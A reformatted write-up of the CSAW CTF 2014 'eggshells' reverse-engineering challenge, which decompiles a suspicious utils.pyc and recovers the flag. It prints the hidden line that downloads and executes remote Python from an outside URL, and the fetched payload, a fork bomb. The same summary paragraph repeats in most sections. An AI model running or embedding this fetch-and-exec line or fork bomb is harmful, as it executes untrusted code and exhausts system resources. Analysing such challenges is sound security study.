# CSAW CTF 2014: eggshells

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3A1B19FC04E5DA0C`
> Repository: ctfs/write-ups-2014
> Original path: csaw-ctf-2014/eggshells/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/csaw-ctf-2014/eggshells/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** CSAW CTF 2014
**Difficulty:** 

## Description

Let’s unzip the provided zip file: This creates a directory eggshells-master that contains a bunch of Python files. One compiled Python file, utils.pyc, stands out. Let’s decompile it using uncompyle2: That URL looks interesting. The flag is trust_is_risky.

## Concept

Let’s unzip the provided zip file: This creates a directory eggshells-master that contains a bunch of Python files. One compiled Python file, utils.pyc, stands out. Let’s decompile it using uncompyle2: That URL looks interesting. The flag is trust_is_risky.

## Objective

Reproduce the documented solution for CSAW CTF 2014: eggshells and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

curl, python, file

## Phases

### analysis: Write-up

Let’s unzip the provided zip file: This creates a directory eggshells-master that contains a bunch of Python files. One compiled Python file, utils.pyc, stands out. Let’s decompile it using uncompyle2: That URL looks interesting. The flag is trust_is_risky.

```bash
unzip eggshells-master.zip
```

### analysis: Write-up (command 2)

Let’s unzip the provided zip file: This creates a directory eggshells-master that contains a bunch of Python files. One compiled Python file, utils.pyc, stands out. Let’s decompile it using uncompyle2: That URL looks interesting. The flag is trust_is_risky.

```bash
uncompyle2 utils.pyc
# 2014.09.22 10:53:48 CEST
#Embedded file name: /Users/kchung/Desktop/CSAW Quals 2014/rev100/utils.py
exec __import__('urllib2').urlopen('http://kchung.co/lol.py').read()
+++ okay decompyling utils.pyc
# decompiled 1 files: 1 okay, 0 failed, 0 verify failed
# 2014.09.22 10:53:48 CEST
```

### analysis: Write-up (command 3)

Let’s unzip the provided zip file: This creates a directory eggshells-master that contains a bunch of Python files. One compiled Python file, utils.pyc, stands out. Let’s decompile it using uncompyle2: That URL looks interesting. The flag is trust_is_risky.

```bash
curl 'http://kchung.co/lol.py'
import os
while True:
    try:
        os.fork()
    except:
        os.system('start')
# <REDACTED_FLAG>
```

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `csaw-ctf-2014/eggshells/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/csaw-ctf-2014/eggshells/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
